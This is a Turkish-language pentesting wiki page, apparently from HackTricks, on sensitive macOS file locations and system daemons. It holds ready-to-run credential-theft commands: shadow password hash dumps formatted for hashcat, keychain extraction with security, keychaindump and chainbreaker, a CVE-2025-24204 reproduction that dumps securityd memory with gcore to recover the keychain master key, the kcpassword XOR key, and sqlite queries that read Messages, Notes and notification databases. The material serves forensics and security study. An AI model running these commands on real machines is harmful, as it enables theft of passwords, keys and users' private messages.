# <span class="translation-source-anchor" id="macos-sensitive-locations--interesting-daemons"></span>macOS Hassas Konumları ve İlgi Çekici Arka Plan Süreçleri

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="passwords"></span>Parolalar

### <span class="translation-source-anchor" id="shadow-passwords"></span>Gölge Parolalar

Gölge parola, kullanıcının yapılandırmasıyla birlikte **`/var/db/dslocal/nodes/Default/users/`** konumundaki plist dosyalarında saklanır.\
Aşağıdaki tek satırlık komut, **kullanıcılarla ilgili tüm bilgileri** (karma bilgileri dâhil) dökmek için kullanılabilir:

```bash
for l in /var/db/dslocal/nodes/Default/users/*; do if [ -r "$l" ];then echo "$l"; defaults read "$l"; fi; done
```

[**Bunun gibi betikler**](https://gist.github.com/teddziuba/3ff08bdda120d1f7822f3baf52e606c2) veya [**şu betik**](https://github.com/octomagon/davegrohl.git) karmayı **hashcat** **biçimine** dönüştürmek için kullanılabilir.

Hashcat biçiminde `-m 7100` (macOS PBKDF2-SHA512) kullanarak hizmet hesapları dışındaki tüm hesapların kimlik bilgilerini döken alternatif bir tek satırlık komut:

```bash
sudo bash -c 'for i in $(find /var/db/dslocal/nodes/Default/users -type f -regex "[^_]*"); do plutil -extract name.0 raw $i | awk "{printf \$0\":\$ml\$\"}"; for j in {iterations,salt,entropy}; do l=$(k=$(plutil -extract ShadowHashData.0 raw $i) && base64 -d <<< $k | plutil -extract SALTED-SHA512-PBKDF2.$j raw -); if [[ $j == iterations ]]; then echo -n $l; else base64 -d <<< $l | xxd -p -c 0 | awk "{printf \"$\"\$0}"; fi; done; echo ""; done'
```

Bir kullanıcının `ShadowHashData` değerini elde etmenin bir başka yolu da `dscl` kullanmaktır: `` sudo dscl . -read /Users/`whoami` ShadowHashData ``

#### <span class="translation-source-anchor" id="convert-copied-shadowhashdata-on-linux"></span>Kopyalanan ShadowHashData'yı Linux'ta dönüştürme

Öznitelik Linux üzerinde parola kırma amacıyla kullanılan bir makineye kopyalandıysa, `ShadowHashData:` etiketini değil, **yalnızca onaltılık baytlarını** `shadowhash.hex` dosyasına kaydedin. Ubuntu'da `libplist-utils`, çözümlenmiş ikili plist dosyasını macOS'taki `plutil` olmadan okunabilir XML'e dönüştürür.<sup>[[5]](#references)</sup>

```bash
sudo apt install libplist-utils
xxd -r -p shadowhash.hex > shadowhash.bplist
plistutil -i shadowhash.bplist -o shadowhash.xml -f xml1
```

XML'de, ayrı SRP doğrulayıcısı yerine **`SALTED-SHA512-PBKDF2`** içindeki `iterations` değerini ve base64 biçimindeki `salt` ile `entropy` değerlerini kullanın. `salt_b64` ve `entropy_b64` değerlerini XML'deki karşılık gelen `<data>` içeriklerle doldurun. Bunları hex'e dönüştürüp Hashcat'in `7100` modu için `$ml$<iterations>$<salt_hex>$<entropy_hex>` tek satır hâline getirin. Bu, ayrıcalıklı erişimle hash elde edildikten sonra çevrimdışı parola tahminidir; ilk erişim veya ayrıcalık yükseltme yöntemi değildir.<sup>[[5]](#references)[[6]](#references)</sup>

```bash
printf '%s' "$salt_b64" | base64 -d | xxd -p -c 2000
printf '%s' "$entropy_b64" | base64 -d | xxd -p -c 2000
```

### /etc/master.passwd

Bu dosya, sistem kimliği **tek kullanıcılı modda** çalışırken **yalnızca kullanılır** (yani pek sık kullanılmaz).

### <span class="translation-source-anchor" id="keychain-dump"></span>Anahtar Zinciri Dökümü

security ikilisiyle **şifresi çözülmüş parolaları dökerken**, kullanıcıdan bu işleme izin vermesini isteyen birkaç istemin görüneceğini unutmayın.

```bash
#security
security dump-trust-settings [-s] [-d] #List certificates
security list-keychains #List keychain dbs
security list-smartcards #List smartcards
security dump-keychain | grep -A 5 "keychain" | grep -v "version" #List keychains entries
security dump-keychain -d #Dump all the info, included secrets (the user will be asked for his password, even if root)
```

Modern macOS'ta en ilgi çekici arka uç depolar genellikle **`~/Library/Keychains/login.keychain-db`** ve **`/Library/Keychains/System.keychain`** konumlarındadır. Bunlar SQLite tabanlı dosyalardır; ancak düz metin erişimi yine de **`securityd`** aracılığıyla sağlanır: ham veritabanını çalmak, kullanıcının parolasını, `SystemKey` değerini veya bellekteki bir ana anahtarı da kurtarmadığınız sürece, çoğunlukla size meta veriler ve şifrelenmiş blob'lar kazandırır.<sup>[[2]](#references)</sup>

### [Keychaindump](https://github.com/juuso/keychaindump)

> [!CAUTION]
> Bu [juuso/keychaindump#10 (yorum)](https://github.com/juuso/keychaindump/issues/10#issuecomment-751218760) yorumuna dayanarak, bu araçların artık Big Sur'da çalışmadığı anlaşılıyor.

### <span class="translation-source-anchor" id="keychaindump-overview"></span>Keychaindump'a Genel Bakış

macOS anahtar zincirlerinden parola çıkarmak için **keychaindump** adlı bir araç geliştirilmiştir; ancak [tartışmada](https://github.com/juuso/keychaindump/issues/10#issuecomment-751218760) belirtildiği üzere Big Sur gibi daha yeni macOS sürümlerinde kısıtlamalarla karşılaşır. **keychaindump** kullanmak için saldırganın erişim sağlaması ve **root** ayrıcalıklarına yükselmesi gerekir. Araç, kullanıcı girişi yapıldığında kolaylık sağlamak amacıyla anahtar zincirinin varsayılan olarak kilidinin açılmış olmasından yararlanır ve uygulamaların kullanıcının parolasını tekrar tekrar girmesine gerek kalmadan zincire erişmesine olanak tanır. Ancak kullanıcı, her kullanımdan sonra anahtar zincirini kilitlemeyi seçerse **keychaindump** etkisiz hâle gelir.

**Keychaindump** , Apple'ın yetkilendirme ve kriptografik işlemler için kullanılan, anahtar zincirine erişimde kritik öneme sahip bir arka plan programı olarak tanımladığı **securityd** adlı belirli bir süreci hedef alarak çalışır. Çıkarma işlemi, kullanıcının giriş parolasından türetilen bir **Ana Anahtar**ın belirlenmesini içerir. Bu anahtar, anahtar zinciri dosyasını okumak için gereklidir. **Ana Anahtar**ı bulmak için **keychaindump** , `vmmap` komutunu kullanarak **securityd** belleğinin yığınını tarar ve `MALLOC_TINY` olarak işaretlenmiş alanlarda olası anahtarları arar. Bu bellek konumlarını incelemek için aşağıdaki komut kullanılır:

```bash
sudo vmmap <securityd PID> | grep MALLOC_TINY
```

Olası ana anahtarları belirledikten sonra **keychaindump** , ana anahtar adayı olabilecek bir değere işaret eden belirli bir deseni (`0x0000000000000018`) bulmak için yığınları tarar. Bu anahtarı kullanabilmek için, **keychaindump** kaynak kodunda açıklandığı üzere, gizlemenin kaldırılması da dâhil olmak üzere ek adımlar gerekir. Bu alana odaklanan analistler, anahtar zincirinin şifresini çözmek için gereken kritik verilerin **securityd** sürecinin belleğinde saklandığını unutmamalıdır. **keychaindump** 'ı çalıştırmak için örnek bir komut:

```bash
sudo ./keychaindump
```

### <span class="translation-source-anchor" id="chainbreaker"></span>zincir kırıcı

[**Chainbreaker**](https://github.com/n0fate/chainbreaker), macOS anahtar zincirinden adli bilişim açısından güvenilir bir şekilde aşağıdaki bilgi türlerini çıkarabilir:

- [hashcat](https://hashcat.net/hashcat/) veya [John the Ripper](https://www.openwall.com/john/) ile kırılmaya uygun, hash'lenmiş anahtar zinciri parolası
- İnternet parolaları
- Genel parolalar
- Özel anahtarlar
- Genel anahtarlar
- X509 sertifikaları
- Güvenli notlar
- Appleshare parolaları

Anahtar zincirinin kilidini açma parolası, [volafox](https://github.com/n0fate/volafox) veya [volatility](https://github.com/volatilityfoundation/volatility) kullanılarak elde edilmiş bir ana anahtar ya da SystemKey gibi bir kilit açma dosyası sağlandığında, Chainbreaker parolaları düz metin olarak da sunar.

Anahtar zincirinin kilidini bu yöntemlerden biriyle açmadan Chainbreaker, kullanılabilir diğer tüm bilgileri görüntüler.

#### <span class="translation-source-anchor" id="dump-keychain-keys"></span>**Anahtar zinciri anahtarlarını dök**

```bash
#Dump all keys of the keychain (without the passwords)
python2.7 chainbreaker.py --dump-all /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-with-systemkey"></span>**SystemKey ile anahtar zinciri anahtarlarını (parolalarla birlikte) dök**

```bash
# First, get the keychain decryption key
# To get this decryption key you need to be root and SIP must be disabled
hexdump -s 8 -n 24 -e '1/1 "%.2x"' /var/db/SystemKey && echo
## Use the previous key to decrypt the passwords
python2.7 chainbreaker.py --dump-all --key 0293847570022761234562947e0bcd5bc04d196ad2345697 /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-cracking-the-hash"></span>**Hash'i kırarak anahtar zinciri anahtarlarını (parolalarla birlikte) dök**

```bash
# Get the keychain hash
python2.7 chainbreaker.py --dump-keychain-password-hash /Library/Keychains/System.keychain
# Crack it with hashcat
hashcat.exe -m 23100 --keep-guessing hashes.txt dictionary.txt
# Use the key to decrypt the passwords
python2.7 chainbreaker.py --dump-all --key 0293847570022761234562947e0bcd5bc04d196ad2345697 /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-with-memory-dump"></span>**Anahtarlık anahtarlarını (parolalarla birlikte) bellek dökümüyle dışa aktar**

Bir **bellek dökümü** almak için [bu adımları izleyin](../index.html#dumping-memory-with-osxpmem)

```bash
#Use volafox (https://github.com/n0fate/volafox) to extract possible keychain passwords
# Unfortunately, Volafox does not support recent macOS versions
python vol.py -i ~/Desktop/show/macosxml.mem -o keychaindump

#Try to extract the passwords using the extracted keychain passwords
python2.7 chainbreaker.py --dump-all --key 0293847570022761234562947e0bcd5bc04d196ad2345697 /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-using-users-password"></span>**Kullanıcının parolasını kullanarak anahtarlık anahtarlarını dışa aktar**

Kullanıcının parolasını biliyorsanız, **kullanıcıya ait anahtarlıkları dışa aktarıp şifrelerini çözmek** için bu parolayı kullanabilirsiniz.

```bash
#Prompt to ask for the password
python2.7 chainbreaker.py --dump-all --password-prompt /Users/<username>/Library/Keychains/login.keychain-db
```

### <span class="translation-source-anchor" id="keychain-master-key-via-gcore-entitlement-cve-2025-24204"></span>`gcore` yetkisi üzerinden Anahtarlık ana anahtarı (CVE-2025-24204)

macOS 15.0 (Sequoia), **`com.apple.system-task-ports.read`** yetkisiyle birlikte `/usr/bin/gcore` dosyasını yayımladı; bu nedenle tüm yerel yöneticiler (veya imzalı kötü amaçlı uygulamalar), **SIP/TCC etkin olsa bile herhangi bir işlemin belleğini dökebiliyordu**. `securityd` işleminin dökümünü almak, **Anahtarlık ana anahtarını** açık biçimde ortaya çıkarır ve kullanıcı parolası olmadan `login.keychain-db` dosyasının şifresini çözmenizi sağlar.<sup>[[1]](#references)</sup>

**Güvenlik açığı bulunan sürümlerde (15.0–15.2) hızlıca yeniden üretme:**

```bash
sudo pgrep securityd        # usually a single PID
sudo gcore -o /tmp/securityd $(pgrep securityd)   # produces /tmp/securityd.<pid>
python3 - <<'PY'
import mmap,re,sys
with open('/tmp/securityd.'+sys.argv[1],'rb') as f:
    mm=mmap.mmap(f.fileno(),0,access=mmap.ACCESS_READ)
    for m in re.finditer(b'\x00\x00\x00\x00\x00\x00\x00\x18.{96}',mm):
        c=m.group(0)
        if b'SALTED-SHA512-PBKDF2' in c: print(c.hex()); break
PY $(pgrep securityd)
```
Çıkarılan onaltılık anahtarı Chainbreaker'a (`--key <hex>`) vererek giriş anahtarlığının şifresini çözün. Apple, yetkiyi **macOS 15.3+** sürümünde kaldırdı; bu nedenle bu yöntem yalnızca yamalanmamış Sequoia sürümlerinde veya güvenlik açığı bulunan ikili dosyayı koruyan sistemlerde çalışır.

### kcpassword

**kcpassword** dosyası, yalnızca sistem sahibi **otomatik girişi etkinleştirdiyse** **kullanıcının giriş parolasını** içerir. Böylece kullanıcıdan parola istenmeden otomatik olarak oturum açılır (bu pek güvenli değildir).

Parola, **`/etc/kcpassword`** dosyasında **`0x7D 0x89 0x52 0x23 0xD2 0xBC 0xDD 0xEA 0xA3 0xB9 0x1F`** anahtarıyla XOR'lanmış olarak saklanır. Kullanıcının parolası anahtardan uzunsa anahtar yeniden kullanılır.\
Bu sayede parola, örneğin [**bu örnekteki**](https://gist.github.com/opshope/32f65875d45215c3677d) gibi betikler kullanılarak oldukça kolay kurtarılabilir.

## <span class="translation-source-anchor" id="interesting-information-in-databases"></span>Veritabanlarındaki İlginç Bilgiler

### <span class="translation-source-anchor" id="messages"></span>Mesajlar

```bash
sqlite3 $HOME/Library/Messages/chat.db .tables
sqlite3 $HOME/Library/Messages/chat.db 'select * from message'
sqlite3 $HOME/Library/Messages/chat.db 'select * from attachment'
sqlite3 $HOME/Library/Messages/chat.db 'select * from deleted_messages'
sqlite3 $HOME/Suggestions/snippets.db 'select * from emailSnippets'
```

### <span class="translation-source-anchor" id="notifications"></span>Bildirimler

**Sequoia** öncesinde Bildirim Merkezi verilerini genellikle **`$(getconf DARWIN_USER_DIR)/com.apple.notificationcenter/db2/db`** konumunda bulabilirsiniz. **Sequoia+** sürümünde Apple, verileri TCC korumalı grup kapsayıcısına taşıdı: **`$HOME/Library/Group Containers/group.com.apple.usernoted/db2/db`**.

İlginç bilgilerin çoğu **blob** sütunlarında saklanır; bu nedenle içeriği çıkarmanız ve insanlar tarafından okunabilir bir biçime dönüştürmeniz gerekir (`plutil -p -`, `strings` veya küçük bir ayrıştırıcı). Hızlı ilk inceleme örnekleri:

```bash
# Legacy location (older releases / affected builds)
DA=$(getconf DARWIN_USER_DIR)
strings "$DA/com.apple.notificationcenter/db2/db" | grep -i -A4 slack
sqlite3 "$DA/com.apple.notificationcenter/db2/db"   "select hex(data) from record order by delivered_date desc limit 1;" | xxd -r -p - | plutil -p -

# Sequoia+ location (TCC-protected)
sqlite3 "$HOME/Library/Group Containers/group.com.apple.usernoted/db2/db"   "select app_identifier, presented, datetime(delivered_date+978307200,'unixepoch'), hex(data) from record order by delivered_date desc limit 5;"
```

#### <span class="translation-source-anchor" id="recent-privacy-issues-notificationcenter-db"></span>Yakın tarihli gizlilik sorunları (NotificationCenter DB)

- macOS **14.7–15.1** sürümlerinde Apple, bildirim başlığı içeriğini yeterli maskeleme olmadan `db2/db` SQLite veritabanında sakladı. **CVE-2024-44292/44293/40838/54504** güvenlik açıkları, herhangi bir yerel kullanıcının veritabanını açarak diğer kullanıcıların bildirim metinlerini okumasına olanak tanıyordu (TCC istemi gösterilmeden).<sup>[[3]](#references)</sup>
- Apple, veritabanını `group.com.apple.usernoted` konumuna taşıyıp daha yeni Sequoia sürümlerinde TCC ile koruyarak bu sorunu giderdi. Bu nedenle güncel sistemlerde veritabanını okumak için genellikle doğru kullanıcı bağlamına veya TCC korumasını aşmaya ihtiyaç duyarsınız.<sup>[[4]](#references)</sup>
- Eski sistemlerde, kalıntıları korumak istiyorsanız güncelleme veya yeniden başlatma öncesinde `db`, `db-wal` ve `db-shm` dosyalarını birlikte kopyalayın.

### <span class="translation-source-anchor" id="notes"></span>Notlar

Kullanıcı **notları** şurada bulunabilir: `~/Library/Group Containers/group.com.apple.notes/NoteStore.sqlite`

```bash
sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite .tables

# ZICNOTEDATA.ZDATA is usually a gzip-compressed protobuf blob
for i in $(sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite "select Z_PK from ZICNOTEDATA;"); do sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite "select writefile('body1.gz.z', ZDATA) from ZICNOTEDATA where Z_PK = '$i';"; zcat body1.gz.z ; done
```

Yukarıdaki tek satırlık komut fazla gürültü oluşturuyorsa `ZICNOTEDATA.ZDATA` dosyasını dışa aktarın, gunzip ile açın ve protobuf'u ayrıştırın: bu genellikle doğrudan SQLite üzerinde `strings` çalıştırmaktan daha güvenilirdir.

### <span class="translation-source-anchor" id="background-tasks--login-items"></span>Arka Plan Görevleri / Giriş Öğeleri

**Ventura**'dan bu yana, kullanıcı tarafından onaylanan giriş öğeleri ve çeşitli arka plan görevleri, **BTM** depolarında izlenir. Bunlara **`~/Library/Application Support/com.apple.backgroundtaskmanagementagent/backgrounditems.btm`** ve sürümlü sistem önbelleği **`/private/var/db/com.apple.backgroundtaskmanagement/BackgroundItems-v<xx>.btm`** dahildir.

Bu dosyalar; kalıcılık mekanizmalarını, yardımcı araçları ve MDM tarafından yönetilen bazı arka plan öğelerini hızlıca belirlemek için kullanışlıdır:

```bash
plutil -p ~/Library/Application\ Support/com.apple.backgroundtaskmanagementagent/backgrounditems.btm | head -100
sfltool dumpbtm
```

Kalıcılık ve BTM'nin iç işleyişi hakkında bilgi için [otomatik başlatma konumları sayfasına](../../macos-auto-start-locations.md#login-items) ve [Arka Plan Görevleri Yönetimi notlarına](../macos-security-protections/README.md#background-tasks-management) bakın.

## <span class="translation-source-anchor" id="preferences"></span>Tercihler

macOS uygulamalarında tercihler **`$HOME/Library/Preferences`** konumunda, iOS'ta ise `/var/mobile/Containers/Data/Application/<UUID>/Library/Preferences` konumunda bulunur.

macOS'ta tercihler dosyasını **değiştirmek** için **`defaults`** CLI aracı kullanılabilir.

**`/usr/sbin/cfprefsd`** , `com.apple.cfprefsd.daemon` ve `com.apple.cfprefsd.agent` XPC hizmetlerini barındırır ve tercihleri değiştirmek gibi işlemler için çağrılabilir.

## OpenDirectory permissions.plist

`/System/Library/OpenDirectory/permissions.plist` dosyası, düğüm özniteliklerine uygulanan izinleri içerir ve SIP tarafından korunur.\
Bu dosya, belirli kullanıcıların `ShadowHashData`, `HeimdalSRPKey` ve `KerberosKeys` gibi hassas bilgilere erişebilmesi için izinleri uid yerine UUID'lerine göre verir:

```xml
[...]
<key>dsRecTypeStandard:Computers</key>
<dict>
	<key>dsAttrTypeNative:ShadowHashData</key>
	<array>
		<dict>
			<!-- allow wheel even though it's implicit -->
			<key>uuid</key>
			<string>ABCDEFAB-CDEF-ABCD-EFAB-CDEF00000000</string>
			<key>permissions</key>
			<array>
				<string>readattr</string>
				<string>writeattr</string>
			</array>
		</dict>
	</array>
	<key>dsAttrTypeNative:KerberosKeys</key>
	<array>
		<dict>
			<!-- allow wheel even though it's implicit -->
			<key>uuid</key>
			<string>ABCDEFAB-CDEF-ABCD-EFAB-CDEF00000000</string>
			<key>permissions</key>
			<array>
				<string>readattr</string>
				<string>writeattr</string>
			</array>
		</dict>
	</array>
[...]
```

## <span class="translation-source-anchor" id="system-notifications"></span>Sistem Bildirimleri

### <span class="translation-source-anchor" id="darwin-notifications"></span>Darwin Bildirimleri

Bildirimlerden sorumlu ana arka plan hizmeti **`/usr/sbin/notifyd`**'dir. Bildirim alabilmek için istemcilerin `com.apple.system.notification_center` Mach portu üzerinden kaydolması gerekir (bunları `sudo lsmp -p <pid notifyd>` ile kontrol edin). Arka plan hizmeti `/etc/notify.conf` dosyasıyla yapılandırılabilir.

Bildirimlerde kullanılan adlar benzersiz ters DNS gösterimleridir. Bir bildirim bu adlardan birine gönderildiğinde, bunu işleyebileceğini belirten istemciler bildirimi alır.

notifyd sürecine SIGUSR2 sinyali gönderip oluşturulan dosyayı okuyarak mevcut durumu dökmek (ve tüm adları görmek) mümkündür: `/var/run/notifyd_<pid>.status`:

```bash
ps -ef | grep -i notifyd
    0   376     1   0 15Mar24 ??        27:40.97 /usr/sbin/notifyd

sudo kill -USR2 376

cat /var/run/notifyd_376.status
[...]
pid: 94379   memory 5   plain 0   port 0   file 0   signal 0   event 0   common 10
  memory: com.apple.system.timezone
  common: com.apple.analyticsd.running
  common: com.apple.CFPreferences._domainsChangedExternally
  common: com.apple.security.octagon.joined-with-bottle
[...]
```

### <span class="translation-source-anchor" id="distributed-notification-center"></span>Dağıtık Bildirim Merkezi

Ana ikili dosyası **`/usr/sbin/distnoted`** olan **Dağıtık Bildirim Merkezi** , bildirim göndermenin başka bir yoludur. Bazı XPC hizmetlerini kullanıma sunar ve istemcileri doğrulamaya çalışmak için bazı denetimler gerçekleştirir.

### <span class="translation-source-anchor" id="apple-push-notifications-apn"></span>Apple Anında İletilen Bildirimler (APN)

Bu durumda uygulamalar **konular** için kaydolabilir. İstemci, **`apsd`** üzerinden Apple sunucularıyla iletişim kurarak bir belirteç oluşturur.\
Ardından sağlayıcılar da bir belirteç oluşturmuş olacak ve istemcilere mesaj göndermek için Apple sunucularına bağlanabilecekler. Bu mesajlar **`apsd`** tarafından yerel olarak alınır ve bildirim, onu bekleyen uygulamaya iletilir.

Tercihler `/Library/Preferences/com.apple.apsd.plist` konumunda bulunur.

macOS'te `/Library/Application\ Support/ApplePushService/aps.db`, iOS'te ise `/var/mobile/Library/ApplePushService` konumunda yerel bir mesaj veritabanı bulunur. Bu veritabanında 3 tablo vardır: `incoming_messages`, `outgoing_messages` ve `channel`.

```bash
sudo sqlite3 /Library/Application\ Support/ApplePushService/aps.db
```

Arka plan programı ve bağlantılar hakkında şu komutla da bilgi edinilebilir:

```bash
/System/Library/PrivateFrameworks/ApplePushService.framework/apsctl status
```

## <span class="translation-source-anchor" id="user-notifications"></span>Kullanıcı Bildirimleri

Bunlar kullanıcının ekranda görmesi gereken bildirimlerdir:

- **`CFUserNotification`**: Bu API, ekranda mesaj içeren bir açılır pencere gösterme olanağı sunar.
- **Bulletin Board**: iOS'te kaybolan ve Bildirim Merkezi'nde saklanan bir başlık görüntüler.
- **`NSUserNotificationCenter`**: macOS'teki eski bildirim merkezi hizmeti. Daha eski sürümlerde veritabanı genellikle `/var/folders/<user temp>/0/com.apple.notificationcenter/db2/db` konumunda bulunur; Sequoia ve sonraki sürümlerde `~/Library/Group Containers/group.com.apple.usernoted/db2/db` konumuna taşınmıştır.

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [HelpNetSecurity – macOS gcore yetkilendirmesi Keychain ana anahtarının çıkarılmasına olanak tanıdı (CVE-2025-24204)](https://www.helpnetsecurity.com/2025/09/04/macos-gcore-vulnerability-cve-2025-24204/)
- [2] [Apple Platform Security – Keychain veri koruması](https://support.apple.com/guide/security/keychain-data-protection-secb0694df1a/web)
- [3] [Rapid7 – Bildirim Merkezi SQLite veri ifşası (CVE-2024-44292 ve diğerleri)](https://www.rapid7.com/db/vulnerabilities/apple-osx-notificationcenter-cve-2024-44292/)
- [4] [9to5Mac – Apple, macOS Sequoia'da Bildirim Merkezi veritabanına ilişkin gizlilik endişelerini gideriyor](https://9to5mac.com/2024/09/01/security-bite-apple-addresses-privacy-concerns-around-notification-center-database-in-macos-sequoia/)
- [5] [SRA Labs – macOS parola kırma](https://labs.sra.io/posts/macospasswordcracking)
- [6] [Hashcat örnek karmaları – macOS v10.8+ (PBKDF2-SHA512)](https://hashcat.net/wiki/doku.php?id=example_hashes)

{{#include ../../../banners/hacktricks-training.md}}
